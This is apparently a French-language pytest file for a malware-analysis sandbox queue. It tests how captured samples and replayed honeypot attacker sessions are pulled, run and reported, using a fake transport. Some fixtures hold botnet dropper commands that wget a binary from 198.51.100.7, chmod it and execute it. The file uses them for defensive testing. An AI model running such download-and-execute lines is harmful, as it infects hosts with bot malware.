# SPDX-License-Identifier: LicenseRef-CMSD-1.0
# Copyright (c) 2026 CyberMind — Gérald Kerma <devel@cybermind.fr>
# Source-Disclosed License — All rights reserved except as expressly granted.
# See LICENCE-CMSD-1.0.md for terms.
"""File du banc (#4574) : tirée par le banc, un échantillon à la fois, rapport renvoyé ; faux transport, aucun réseau."""
import fcntl
import hashlib
import json
import os
import sys
import time
from pathlib import Path

import pytest
from cryptography.hazmat.primitives import serialization
from cryptography.hazmat.primitives.asymmetric.ed25519 import Ed25519PrivateKey

PKG = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(PKG))
sys.path.insert(0, str(PKG.parents[1] / "common"))
from sas_banc import file as fb  # noqa: E402
from sas_banc import honeyevent as h  # noqa: E402
from sas_banc import zipae  # noqa: E402
from sas_banc.clone import Chemins, ErreurBanc  # noqa: E402

ELF = b"\x7fELF" + b"\x01" * 60
SHA = hashlib.sha256(ELF).hexdigest()


class FauxTransport:
    def __init__(self, file, zips=None, sessions=None, catalogue=None):
        self.f, self.zips, self.envois, self.tires = list(file), zips or {}, [], []
        self.sessions, self.cat = sessions or {}, catalogue or {}

    def file(self):
        return [x if isinstance(x, tuple) else ("echantillon", x) for x in self.f]

    def session(self, ident):
        return self.sessions[ident]

    def catalogue(self):
        return dict(self.cat)

    def echantillon(self, sha):
        self.tires.append(sha)
        return self.zips[sha]

    def rapport(self, corps):
        assert len(corps) <= 16 * 1024
        self.envois.append(json.loads(corps))


def faux_passer(c: Chemins, appels: list):
    def passer(entrant, chemins=None):
        appels.append(Path(entrant).read_bytes())
        ident = "20261208100000-" + f"{len(appels):08x}"
        d = c.passages / ident
        (d / "charges").mkdir(parents=True)
        (d / "rapport.json").write_text(json.dumps({
            "id": ident, "arch": "arm", "sha256": hashlib.sha256(appels[-1]).hexdigest(), "debut": "2026-12-08T10:00:00Z",
            "fin": "2026-12-08T10:01:00Z", "echeance": False, "erreur": None, "fichiers": []}))
        return d
    return passer


@pytest.fixture
def c(tmp_path):
    c = Chemins(tmp_path)
    c.passages.mkdir(parents=True)
    c.run.mkdir(parents=True)
    return c


def test_file_vide_rien(c):
    appels = []
    t = FauxTransport([])
    assert fb.tour(c, t, "gk6", faux_passer(c, appels))["etat"] == "vide"
    assert appels == [] and t.envois == [] and t.tires == []


def test_file_traite_un_a_la_fois(c):
    autre = b"#!/bin/sh\necho x\n"
    sha2 = hashlib.sha256(autre).hexdigest()
    t = FauxTransport([SHA, sha2], {SHA: zipae.ecrire([(SHA, ELF)]), sha2: zipae.ecrire([(sha2, autre)])})
    appels = []
    (c.run / "demande-file").touch()
    b = fb.tour(c, t, "gk6", faux_passer(c, appels))
    assert b["etat"] == "passe" and b["sha256"] == SHA
    assert appels == [ELF] and t.tires == [SHA]           # UN seul échantillon par tour
    assert not (c.run / "demande-file").exists()
    (env,) = t.envois
    assert env["echantillon"] == SHA and h.valider(env["evenement"]) == []
    assert not list((c.passages.parent / "entrants").iterdir())  # échantillon clair retiré
    d = c.passages / b["passage"]
    assert (d / "envoye").exists() and (d / f"passage-{d.name}.zip").exists()
    # Un second tour concurrent (verrou de la file tenu) ne fait rien.
    fd = os.open(c.run / "file.verrou", os.O_RDWR)
    fcntl.flock(fd, fcntl.LOCK_EX)
    try:
        assert fb.tour(c, t, "gk6", faux_passer(c, appels))["etat"] == "occupe"
    finally:
        os.close(fd)
    assert len(appels) == 1


def test_passage_en_cours_reporte(c):
    t = FauxTransport([SHA], {SHA: zipae.ecrire([(SHA, ELF)])})

    def occupe(entrant, chemins=None):
        raise ErreurBanc("passage_en_cours")
    assert fb.tour(c, t, "gk6", occupe)["etat"] == "reporte"
    assert t.envois == [] and fb._refuses(c) == {}


def test_empreinte_ou_arch_refusees_ne_sont_plus_tirees(c):
    t = FauxTransport([SHA], {SHA: zipae.ecrire([(SHA, b"autre contenu")])})
    assert fb.tour(c, t, "gk6", faux_passer(c, []))["raison"] == "empreinte"
    assert fb.tour(c, t, "gk6", faux_passer(c, []))["etat"] == "vide"


def test_rapport_non_accepte_renvoye_au_tour_suivant(c):
    t = FauxTransport([SHA], {SHA: zipae.ecrire([(SHA, ELF)])})

    def echec(corps):
        raise fb.Refus("HTTP 503")
    t.rapport = echec
    with pytest.raises(fb.Refus):
        fb.tour(c, t, "gk6", faux_passer(c, []))
    t2 = FauxTransport([])
    assert fb.tour(c, t2, "gk6", faux_passer(c, []))["renvoyes"] == 1
    assert t2.envois[0]["echantillon"] == SHA


def test_transport_signe_chemin_exact(monkeypatch):
    """Le jeton porte la méthode et le chemin exacts vus par l'API de la box d'analyse."""
    import jwt
    cle = Ed25519PrivateKey.generate().private_bytes(serialization.Encoding.PEM, serialization.PrivateFormat.PKCS8,
                                                      serialization.NoEncryption())
    vus = []

    class R:
        def __init__(self, b):
            self.b = b

        def __enter__(self):
            return self

        def __exit__(self, *a):
            return False

        def read(self, n):
            return self.b

    def ouvrir(req, timeout):
        vus.append(req)
        return R(json.dumps({"file": ["a" * 64, "zz"]}).encode() if req.full_url.endswith("/file") else b"{}")
    t = fb.Transport({"nom": "gk2", "adresse": "10.10.0.1"}, cle, ouvrir)
    assert t.file() == [("echantillon", "a" * 64)]
    t.rapport(b'{"x":1}')
    for req, (m, ch) in zip(vus, (("GET", "/banc/file"), ("POST", "/banc/rapport"))):
        p = jwt.decode(req.get_header("Authorization")[7:], options={"verify_signature": False})
        assert (req.get_method(), p["methode"], p["chemin"], p["aud"], p["sub"]) == (m, m, ch, "gk2", "sas-banc")
        assert req.full_url == f"http://10.10.0.1:8799/api/v1/sas-analyse{ch}"
    assert time.time() - p["iat"] < 5


def test_conf(tmp_path):
    p = tmp_path / "c.toml"
    p.write_text('[analyse]\nnom = "gk2"\nadresse = "10.10.0.1"\n')
    assert fb.lire_conf(p) == {"nom": "gk2", "adresse": "10.10.0.1"}
    p.write_text('[analyse]\nnom = "gk2"\nadresse = "192.168.1.1"\n')
    assert fb.lire_conf(p) is None
    assert fb.lire_conf(tmp_path / "absent") is None


# --- Analyseur automatique : sessions rejouées (#4574) ----------------------------------------------------------------
IDENT = "20261208T084240Z-82e97bf1b520"
CHARGE = b"\x7fELF" + b"\x02" * 60
SHA_CHARGE = hashlib.sha256(CHARGE).hexdigest()


def session_jsonl(cmds):
    lignes = [{"t": "2026-12-08T08:42:40Z", "session": IDENT, "type": "debut", "decor": "arm6"}]
    lignes += [{"t": "2026-12-08T08:42:41Z", "session": IDENT, "type": "commande", "commande": x} for x in cmds]
    return "".join(json.dumps(x) + "\n" for x in lignes).encode()


def faux_rejouer(c: Chemins, vus: dict):
    def passer(entrant, chemins=None, catalogue=None, session=None):
        assert entrant is None and session is not None
        vus["session"] = Path(session).read_bytes()
        vus["catalogue"] = sorted((p.name, p.read_bytes()) for p in Path(catalogue).iterdir()) if catalogue else []
        ident = "20261208110000-0000abcd"
        d = c.passages / ident
        (d / "charges").mkdir(parents=True)
        (d / "rapport.json").write_text(json.dumps({
            "id": ident, "arch": "sh", "sha256": "0" * 64, "debut": "2026-12-08T11:00:00Z",
            "fin": "2026-12-08T11:01:00Z", "echeance": False, "erreur": None, "fichiers": [],
            "contacts": [{"ip": "x"}] * 3, "c2": [{"fichier": "x.arm7"}], "catalogue": [{"nom": "x.arm7"}],
            "rejeu": {"session": IDENT, "decor": "arm6", "etapes": 2}}))
        (d / "scenario.json").write_text(json.dumps({"etapes": [{"sortie": "abc"}, {"sortie": "é"}]}))
        return d
    return passer


def test_session_rejouee_avec_catalogue_et_resume(c):
    t = FauxTransport([("session", IDENT)], {SHA_CHARGE: zipae.ecrire([(SHA_CHARGE, CHARGE)])},
                      {IDENT: session_jsonl(["cd /tmp", "wget http://198.51.100.7/x.arm7; chmod +x x.arm7"])},
                      {"x.arm7": SHA_CHARGE, "y.mips": "1" * 64})
    vus = {}
    b = fb.tour(c, t, "gk6", faux_rejouer(c, vus))
    assert b["etat"] == "passe" and b["session"] == IDENT and b["catalogue"] == 1
    assert vus["catalogue"] == [("x.arm7", CHARGE)]          # seul le nom présent dans les commandes est tiré
    assert t.tires == [SHA_CHARGE]
    (env,) = t.envois
    assert env["session"] == IDENT and "echantillon" not in env and h.valider(env["evenement"]) == []
    assert env["resume"] == {"contacts": 3, "c2": 1, "catalogue": 1, "etapes": 2, "sortie_octets": 5}
    assert not list((c.passages.parent / "entrants").iterdir())   # session et catalogue retirés


def test_session_sans_commande_refusee_localement(c):
    t = FauxTransport([("session", IDENT)], sessions={IDENT: session_jsonl([])})
    assert fb.tour(c, t, "gk6", faux_rejouer(c, {}))["etat"] == "refuse"
    assert fb._refuses(c) == {"s-" + IDENT: "session_invalide"}
    assert fb.tour(c, t, "gk6", faux_rejouer(c, {}))["etat"] == "vide"


def test_rapport_de_session_renvoye(c):
    t = FauxTransport([("session", IDENT)], sessions={IDENT: session_jsonl(["id"])})

    def echec(corps):
        raise fb.Refus("HTTP 503")
    t.rapport = echec
    with pytest.raises(fb.Refus):
        fb.tour(c, t, "gk6", faux_rejouer(c, {}))
    t2 = FauxTransport([])
    assert fb.tour(c, t2, "gk6", faux_rejouer(c, {}))["renvoyes"] == 1
    assert t2.envois[0]["session"] == IDENT and t2.envois[0]["resume"]["etapes"] == 2


def test_transport_file_typee_et_routes_session_catalogue():
    cle = Ed25519PrivateKey.generate().private_bytes(serialization.Encoding.PEM, serialization.PrivateFormat.PKCS8,
                                                      serialization.NoEncryption())
    vus = []

    class R:
        def __init__(self, b):
            self.b = b

        def __enter__(self):
            return self

        def __exit__(self, *a):
            return False

        def read(self, n):
            return self.b

    reponses = {"/file": {"file": [{"type": "session", "id": IDENT}, {"type": "session", "id": "../x"},
                                   {"type": "echantillon", "id": "b" * 64}, {"type": "autre", "id": "c" * 64}]},
                "/catalogue": {"catalogue": {"x.arm7": SHA_CHARGE, "..": SHA_CHARGE, "y": "zz"}}}

    def ouvrir(req, timeout):
        vus.append(req.full_url)
        cle_ = next((k for k in reponses if req.full_url.endswith(k)), None)
        return R(json.dumps(reponses[cle_]).encode() if cle_ else b"jsonl")
    t = fb.Transport({"nom": "gk2", "adresse": "10.10.0.1"}, cle, ouvrir)
    assert t.file() == [("session", IDENT), ("echantillon", "b" * 64)]
    assert t.catalogue() == {"x.arm7": SHA_CHARGE}
    assert t.session(IDENT) == b"jsonl"
    assert vus[-1].endswith(f"/banc/session/{IDENT}")


def test_script_chargeur_recoit_les_robots_qu_il_nomme(c):
    """#4574 : un chargeur shell en file (échantillon, pas session) reçoit les charges déjà collectées qu'il nomme."""
    script = b"#!/bin/sh\ncd /tmp; wget http://198.51.100.7/bot.aarch64; chmod +x bot.aarch64; ./bot.aarch64\n"
    sha_s = hashlib.sha256(script).hexdigest()
    robot = b"\x7fELF" + b"\x02" * 60
    sha_r = hashlib.sha256(robot).hexdigest()
    t = FauxTransport([sha_s], {sha_s: zipae.ecrire([(sha_s, script)]), sha_r: zipae.ecrire([(sha_r, robot)])},
                      catalogue={"bot.aarch64": sha_r, "bot.mips": "1" * 64})
    vus = {}

    def passer(entrant, chemins=None, catalogue=None):
        vus["catalogue"] = sorted((p.name, p.read_bytes()) for p in Path(catalogue).iterdir())
        return faux_passer(c, [])(entrant, chemins)
    b = fb.tour(c, t, "gk6", passer)
    assert b["etat"] == "passe" and b["catalogue"] == 1
    assert vus["catalogue"] == [("bot.aarch64", robot)]
    assert t.tires == [sha_s, sha_r]
    assert not [p for p in (c.passages.parent / "entrants").iterdir() if p.name.startswith("catalogue-")]


def test_elf_ne_tire_pas_de_catalogue(c):
    t = FauxTransport([SHA], {SHA: zipae.ecrire([(SHA, ELF)])}, catalogue={"x": "1" * 64})
    assert fb.tour(c, t, "gk6", faux_passer(c, []))["etat"] == "passe" and t.tires == [SHA]
    assert fb._est_script(b"#!/bin/sh\n") and fb._est_script(b"cd /tmp\n") and not fb._est_script(ELF)


def test_element_non_servi_ne_bloque_plus_la_file(c):
    """Terrain 09/12 : une session en file mais servie en 404 a bloqué la file 1 h ; elle est écartée 30 min et le
    tour passe à l'élément suivant ; tout autre refus remonte toujours."""
    t = FauxTransport([("session", "20261208T162045Z-e0007d486f35"), SHA], {SHA: zipae.ecrire([(SHA, ELF)])})

    def absente(ident):
        raise fb.Refus(f"/banc/session/{ident} : HTTP 404")
    t.session = absente
    appels = []
    b = fb.tour(c, t, "gk6", faux_passer(c, appels))
    assert b["etat"] == "passe" and b["sha256"] == SHA and appels == [ELF]
    assert b["sautes"] == ["s-20261208T162045Z-e0007d486f35"]
    assert "s-20261208T162045Z-e0007d486f35" in fb._absents(c)
    assert fb._absents(c, time.time() + fb.ABSENT_S + 1) == {}   # de nouveau tentée après 30 min

    def panne(ident):
        raise fb.Refus("HTTP 503")
    t2 = FauxTransport([("session", "20261208T162129Z-88cf7eb9c178")])
    t2.session = panne
    with pytest.raises(fb.Refus):
        fb.tour(c, t2, "gk6", faux_passer(c, []))
